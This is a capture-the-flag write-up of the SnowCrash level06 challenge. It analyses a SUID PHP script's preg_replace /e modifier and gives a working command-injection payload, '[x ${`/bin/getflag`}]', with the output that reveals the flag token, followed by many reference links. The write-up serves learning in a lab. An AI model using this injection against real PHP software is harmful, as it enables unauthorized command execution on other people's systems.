# Abstract

```console
level06@SnowCrash:~$ echo '[x ${`/bin/getflag`}]' > /tmp/regex.txt
level06@SnowCrash:~$ ./level06 /tmp/regex.txt
PHP Notice:  Undefined variable: Check flag.Here is your token : wiok45aaoguiboiki2tuin6ub
 in /home/user/level06/level06.php(4) : regexp code on line 1
```

***

# Steps

## Initial indications

In the home directory we find two files: 

```console
level06@SnowCrash:~$ ll
total 12
-rwsr-x---+ 1 flag06 level06 7503 Aug 30  2015 level06
-rwxr-x---  1 flag06 level06  356 Mar  5  2016 level06.php
```

We can see a SUID executable from _flag06_ `level06` and the following [php script](https://github.com/hennneh/snow-crash/wiki/Commands-and-Tools#phpperllua-scripting) `level06.php` (prettified here for better readability).

```shell
#!/usr/bin/php
<?php
function y($m)
{
        $m = preg_replace("/\./", " x ", $m);
        $m = preg_replace("/@/", " y", $m);
        return $m;
}

function x($y, $z)
{
        $a = file_get_contents($y);
        $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
        $a = preg_replace("/\[/", "(", $a);
        $a = preg_replace("/\]/", ")", $a);
        return $a;
}

$r = x($argv[1], $argv[2]);
print $r;
?>
```

`find` and `ltrace` lead to no usable results in that level.

## Script analysis

The script uses the absolute path `#!/usr/bin/php`, so we can't exploit or intercept it. It has two functions, called `x` and `y`. The variable `$r` is initialized with the return value of the function call `x` and takes two command line arguments as parameters. Then `$r` is printed. 

```shell
$r = x($argv[1], $argv[2]);
print $r;
```

Since the script uses command line arguments without verification, we might be able to inject malicious code here. Let's take a closer look at what function `x` does. It takes our two command line arguments, but only every uses one of them. So we're going to ignore the second one from here on out.

```shell
function x($y, $z)
{
        $a = file_get_contents($y);
        $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
        $a = preg_replace("/\[/", "(", $a);
        $a = preg_replace("/\]/", ")", $a);
        return $a;
}
```

The first argument however is used by a `file_get_contents()` call [[2]](https://www.php.net/manual/en/function.file-get-contents.php), which means that we need to provide a path to a file. The contents of said file are then returned as a string and used to initialize variable `$a`.

```shell
$a = file_get_contents($y);
```

`$a` is then updated by a `preg_replace()` call, which uses regex to replace only certain parts of the string. [[1]](https://www.w3schools.com/php/php_regex.asp)

```shell
$a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a);
```

Important to note is the `/e` here, as it is an operator that treats the next expression as a pure php statement.

With this we're calling function `y` as follows: 

```shell
y(\"\\2\")
```

The `\2` is a backreference that goes two arguments to the left to our previous expression. There we only need to match our string to the regex pattern.

## Regex matching

With this initial analysis we can try and match our input from our file, which is converted to a string to the first regex-pattern in the `preg_replace()` call. 

```shell
"/(\[x (.*)\])/e"
```

Thankfully we only need to start our input with `[x` followed by our injection and finally the `]` to end the expression, as the `\` are escape characters and the `(.*)` is a wildcard, which will be addressed by the backreferencing of the second argument. 

## The injection

In order to run shell commands we can use backticks around our expression. These alone won't be enough however, as php will treat the input as a string. In order to escape this we can use variable variable names. They take the value of a variable and treat it as the name for another variable. As we do not have another variable, the program is going to crash and won't treat the injection as a string any longer, which runs our input as a shell command. 

```shell
[x ${`/bin/getflag`}]
```

***

# Sources
[1] [https://www.w3schools.com/php/php_regex.asp](https://www.w3schools.com/php/php_regex.asp)

[2] [https://www.php.net/manual/en/function.file-get-contents.php](https://www.php.net/manual/en/function.file-get-contents.php)

Exploit of preg_replace() call:

[3] [https://captainnoob.medium.com/command-execution-preg-replace-php-function-exploit-62d6f746bda4](https://captainnoob.medium.com/command-execution-preg-replace-php-function-exploit-62d6f746bda4)

[4] [https://www.yeahhub.com/code-execution-preg_replace-php-function-exploitation/](https://www.yeahhub.com/code-execution-preg_replace-php-function-exploitation/)

Regex:

[5] [http://xenon.stanford.edu/~xusch/regexp/](http://xenon.stanford.edu/~xusch/regexp/)

link dump (probably useless):

[6] [https://www.guru99.com/php-regular-expressions.html](https://www.guru99.com/php-regular-expressions.html)

[7] [https://stackoverflow.com/questions/18365528/php-regex-with-or-without-trailing-slashes](https://stackoverflow.com/questions/18365528/php-regex-with-or-without-trailing-slashes)

[8] [https://stackoverflow.com/questions/16986331/can-someone-explain-the-e-regex-modifier](https://stackoverflow.com/questions/16986331/can-someone-explain-the-e-regex-modifier)

[9] [https://www.php.net/manual/en/functions.arguments.php#functions.variable-arg-list](https://www.php.net/manual/en/functions.arguments.php#functions.variable-arg-list)

[10] [https://www.php.net/manual/en/migration70.new-features.php](https://www.php.net/manual/en/migration70.new-features.php)

[11] [https://www.php.net/manual/en/regexp.reference.back-references.php](https://www.php.net/manual/en/regexp.reference.back-references.php)

To understand used regex (especially the backreferencing):

https://infoheap.com/php-preg_replace-online/code2/8523-data1/
![image](https://user-images.githubusercontent.com/64751701/206330165-2e68529b-c189-470a-8576-152fcf244b06.png)

preg_replace (and backreferencing):

[12] [https://stackoverflow.com/questions/15047282/php-preg-replace-backreferencing](https://stackoverflow.com/questions/15047282/php-preg-replace-backreferencing)

best link on that topic -> [13] [https://infoheap.com/php-preg_replace-back-reference-in-replacement-text/](https://infoheap.com/php-preg_replace-back-reference-in-replacement-text/)

[14] [https://www.php.net/manual/en/function.preg-replace.php](https://www.php.net/manual/en/function.preg-replace.php)

[15] [https://www.regular-expressions.info/backref.html](https://www.regular-expressions.info/backref.html)

[16] [https://www.regular-expressions.info/php.html](https://www.regular-expressions.info/php.html)

[17] [https://www.w3schools.com/php/func_regex_preg_replace.asp](https://www.w3schools.com/php/func_regex_preg_replace.asp)

file permissions (complete):

[18] [https://www.ibm.com/docs/en/zos/2.4.0?topic=descriptions-ls-list-file-directory-names-attributes](https://www.ibm.com/docs/en/zos/2.4.0?topic=descriptions-ls-list-file-directory-names-attributes)

execute php commands:

[19] [https://sushant747.gitbooks.io/total-oscp-guide/content/webshell.html](https://sushant747.gitbooks.io/total-oscp-guide/content/webshell.html)

variable usage in preg_replace:

[20] [http://www.madirish.net/402](http://www.madirish.net/402)

not relevant -> https://www.php.net/manual/de/function.shell-exec.php

not relevant -> https://www.w3schools.com/php/func_misc_eval.asp

general preg_replace e modifier vulnerability:

best link on that topic -> https://stackoverflow.com/questions/16986331/can-someone-explain-the-e-regex-modifier

https://stackoverflow.com/questions/44029491/how-to-abuse-the-preg-replace-code-execution-vulnerability-in-bt-pentesting-lab

https://stackoverflow.com/questions/33093133/exploiting-preg-replace-e-modifier-in-php

regex in php with trailing slashes:

https://stackoverflow.com/questions/18365528/php-regex-with-or-without-trailing-slashes

another link dump with pretty useless stuff:

https://stackoverflow.com/questions/6432931/suid-issues-with-php-apache

https://stackoverflow.com/questions/7093860/php-shell-exec-vs-exec

https://www.php.net/manual/en/language.operators.execution.php

https://www.php.net/manual/en/function.shell-exec.php

https://www.w3schools.com/php/php_variables.asp -> those actually helped in the end

https://www.php.net/manual/en/language.types.string.php#language.types.string.parsing.simple -> also helped with the syntax

https://serverfault.com/questions/75620/ubuntu-let-a-user-run-a-script-with-root-permissions -> why the other approach didn't work

https://stackoverflow.com/questions/6432931/suid-issues-with-php-apache

https://serverfault.com/questions/282835/apache-mod-php-ignores-suid


***


# Appendix